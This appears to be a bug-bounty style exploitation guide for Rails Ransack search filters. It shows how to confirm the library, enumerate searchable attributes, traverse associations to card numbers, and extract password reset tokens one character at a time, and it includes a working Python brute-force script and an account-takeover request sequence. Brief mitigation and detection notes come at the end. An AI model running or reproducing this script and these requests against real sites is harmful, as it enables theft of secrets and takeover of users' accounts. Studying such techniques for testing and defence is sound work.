# ORM Search Filter Data Exfiltration via Ransack

## Overview

Rails Ransack exposes powerful filter predicates by default → char-by-char extraction of attributes on associated DB models (password reset tokens, API keys, hashed passwords). Pre-4.0.0 without explicit restriction, attacker traverses associations and exfiltrates column values via boolean inference. P3 (data access); escalates to P1 if yields ATO via token extraction.

**Fixed in Ransack 4.0.0**: requires explicit allowlists via `ransackable_attributes`.

## Indicators of Vulnerability

- Rails app with search accepting `q[field_predicate]=value`
- Ransack in `Gemfile`/`Gemfile.lock` (< 4.0.0 vulnerable by default)
- Search responses vary by record presence (count diffs, results)
- Errors/stack traces referencing `Ransack`, `ransackable`
- `q[field_eq]`, `q[field_cont]`, `q[field_start]` accepted

## Exploitation

### 1. Confirm Ransack

```
GET /api/v1/users?q[email_eq]=test@target.example.com HTTP/1.1
Host: target.example.com
```
Filtered results or valid empty set (not error) → Ransack active.

### 2. Enumerate searchable attributes

```
GET /api/v1/users?q[reset_password_token_start]=a HTTP/1.1
# → SQL: WHERE users.reset_password_token LIKE 'a%'
# Non-error response (even 0 results) = attribute searchable
```

### 3. Traverse associations

```
GET /api/v1/users?q[payment_profiles_card_number_start]=4111 HTTP/1.1
# Pattern: association_name_column_name_predicate
```

### 4. Char-by-char extraction

```python
import requests
import string

TARGET = "https://target.example.com/api/v1/users"
CHARSET = string.ascii_lowercase + string.digits

def brute_force_token():
    known = ""
    while True:
        found = False
        for char in CHARSET:
            resp = requests.get(TARGET, params={
                "q[reset_password_token_start]": known + char
            })
            if resp.json()["count"] > 0:
                known += char
                found = True
                break
        if not found:
            break
    return known

token = brute_force_token()
print(f"Reset token: {token}")
```

## Example Requests

```
# Char matches:
GET /api/v1/users?q[reset_password_token_start]=a3f HTTP/1.1
# {"count": 1, "results": [{"id": 42, "name": "John Doe"}]}

# No match:
GET /api/v1/users?q[reset_password_token_start]=a3g HTTP/1.1
# {"count": 0, "results": []}

# Association traversal:
GET /api/v1/users?q[payment_profiles_card_number_start]=4111 HTTP/1.1
```

## Validation

**CONFIRM:** `GET /api/v1/users?q[id_eq]=1` → filtered response confirms Ransack active.

**EXPLOIT — ATO:**
```
POST /api/v1/password/reset HTTP/1.1
{"email": "victim@target.example.com"}

# Extract token via brute force, then:
POST /api/v1/password/update HTTP/1.1
{"reset_password_token": "<extracted_token>", "password": "attacker_password"}
```

## Other Vulnerable ORMs

| ORM | Pattern | Notes |
|-----|---------|-------|
| Rails Ransack (< 4.0.0) | `q[field_start]=a` | Default allows all attrs/associations |
| Hasura (GraphQL) | `{field: {_like: "a%"}}` | Check permission rules on columns |
| Old Sequelize (Node.js) | `{"field": {"$like": "a%"}}` | Operator injection via JSON |

## Mitigation

```ruby
def self.ransackable_attributes(auth_object = nil)
  ["name", "email"]  # Only searchable fields
end

def self.ransackable_associations(auth_object = nil)
  []  # No association traversal
end
```

## Key Takeaways

- Ransack < 4.0.0 defaults to all attributes/associations searchable — most devs never restrict
- Test: `q[]` syntax on Rails search endpoints; check `Gemfile.lock` for Ransack version
- P3 (data exfil) → P1 if password reset tokens / admin creds extractable for ATO
- Boolean extraction across ORMs: Hasura `_like`, Sequelize `$like`
- Detection: high-volume sequential requests to search endpoints with incrementing prefixes
